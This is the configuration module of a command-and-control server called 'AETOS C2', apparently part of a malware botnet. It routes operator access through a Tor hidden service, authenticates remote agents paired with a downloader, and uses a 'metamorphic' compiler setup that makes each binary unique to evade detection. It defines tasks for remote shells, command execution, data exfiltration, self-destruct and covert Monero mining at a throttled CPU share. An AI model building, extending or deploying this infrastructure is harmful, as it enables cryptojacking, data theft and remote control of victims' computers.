"""
AETOS C2 — Configuration Module
─────────────────────────────────
Central configuration for the AETOS C2 server.
All operational parameters are defined here.
"""

import os
import secrets
from pathlib import Path

# ─── Base Paths ─────────────────────────────────────────────────────────────────

BASE_DIR = Path(__file__).resolve().parent
DATA_DIR = BASE_DIR / "data"
MODULES_DIR = BASE_DIR / "modules"
BUILD_DIR = BASE_DIR / "build_cache"
FRONTEND_DIR = BASE_DIR / "frontend"

# Ensure directories exist
for d in [DATA_DIR, MODULES_DIR, BUILD_DIR]:
    d.mkdir(parents=True, exist_ok=True)


# ─── Database ──────────────────────────────────────────────────────────────────

DATABASE_URL = os.environ.get(
    "AETOS_DB_URL",
    "postgresql+asyncpg://aetos:CHANGEME_DB_PASSWORD@127.0.0.1:5432/aetos_c2"
)

# SQLite fallback for development
DATABASE_URL_SQLITE = f"sqlite+aiosqlite:///{DATA_DIR / 'aetos.db'}"


# ─── Server ────────────────────────────────────────────────────────────────────

# The C2 listens only on localhost — Tor Hidden Service handles external access
LISTEN_HOST = "127.0.0.1"
LISTEN_PORT = int(os.environ.get("AETOS_PORT", "8443"))

# Operator dashboard credentials (change these!)
OPERATOR_USERNAME = os.environ.get("AETOS_OP_USER", "operator")
OPERATOR_PASSWORD = os.environ.get("AETOS_OP_PASS", secrets.token_hex(24))

# JWT secret for operator session management
JWT_SECRET = os.environ.get("AETOS_JWT_SECRET", secrets.token_hex(32))
JWT_ALGORITHM = "HS256"
JWT_EXPIRY_HOURS = 12


# ─── Agent Authentication ──────────────────────────────────────────────────────

# Pre-shared key for agent HMAC challenge-response authentication
# MUST match the value in the downloader's config.h
AGENT_PSK = os.environ.get(
    "AETOS_AGENT_PSK",
    "CHANGEME-GENERATE-RANDOM-64CHAR-HEX-STRING-PER-CAMPAIGN-HERE!!"
)

# Challenge nonce size in bytes
CHALLENGE_NONCE_SIZE = 32

# Maximum time (seconds) between agent check-ins before marking as DEAD
AGENT_TIMEOUT_SECONDS = 3600  # 1 hour


# ─── Cryptography ──────────────────────────────────────────────────────────────

# ECDH curve for key exchange with agents
ECDH_CURVE = "prime256v1"  # NIST P-256

# AES-256-GCM parameters
AES_KEY_SIZE = 32       # bytes
AES_IV_SIZE = 12        # bytes
AES_TAG_SIZE = 16       # bytes

# HKDF parameters (must match downloader)
HKDF_INFO = "aetos-session-v1"
HKDF_SALT = "f7a91c3e2b8d054a"


# ─── Metamorphic Engine ────────────────────────────────────────────────────────

# Compiler to use for on-the-fly binary generation
METAMORPHIC_COMPILER = os.environ.get("AETOS_COMPILER", "gcc")
METAMORPHIC_COMPILER_FLAGS = [
    "-O2", "-s", "-fno-exceptions", "-fno-rtti",
    "-fno-stack-protector", "-fvisibility=hidden",
    "-ffunction-sections", "-fdata-sections",
    "-Wl,--gc-sections", "-Wl,--strip-all",
]

# Transformation intensity (0.0 = none, 1.0 = maximum)
TRANSFORM_INTENSITY = 0.7

# Maximum time to wait for compilation (seconds)
COMPILATION_TIMEOUT = 120

# Cache compiled binaries (set to False for maximum uniqueness)
ENABLE_BUILD_CACHE = False


# ─── Tasking ───────────────────────────────────────────────────────────────────

# Supported task types
TASK_TYPES = [
    "START_MINING",
    "STOP_MINING",
    "UPDATE_MODULE",
    "SELF_DESTRUCT",
    "SLEEP",
    "CHECKIN",
    "EXECUTE",
    "EXFILTRATE",
    "SHELL",
]

# Default mining pool configuration (for crypto mining payload)
DEFAULT_MINING_CONFIG = {
    "pool": "pool.supportxmr.com:443",
    "wallet": "YOUR_XMR_WALLET_ADDRESS_HERE",
    "worker": "aetos-{agent_id}",
    "algo": "rx/0",
    "threads": 0,  # 0 = auto-detect
    "max_cpu_usage": 50,  # percentage
    "tls": True,
}


# ─── Tor Hidden Service ────────────────────────────────────────────────────────

TOR_SOCKS_PORT = 9050
TOR_CONTROL_PORT = 9051
TOR_HIDDEN_SERVICE_DIR = os.environ.get(
    "AETOS_HS_DIR",
    "/var/lib/tor/aetos_hidden_service"
)


# ─── Logging ────────────────────────────────────────────────────────────────────

# Log level: DEBUG, INFO, WARNING, ERROR, CRITICAL
LOG_LEVEL = os.environ.get("AETOS_LOG_LEVEL", "INFO")

# Log to file (in addition to stdout)
LOG_FILE = DATA_DIR / "aetos_c2.log"

# Rotate log files
LOG_MAX_SIZE_MB = 50
LOG_BACKUP_COUNT = 5
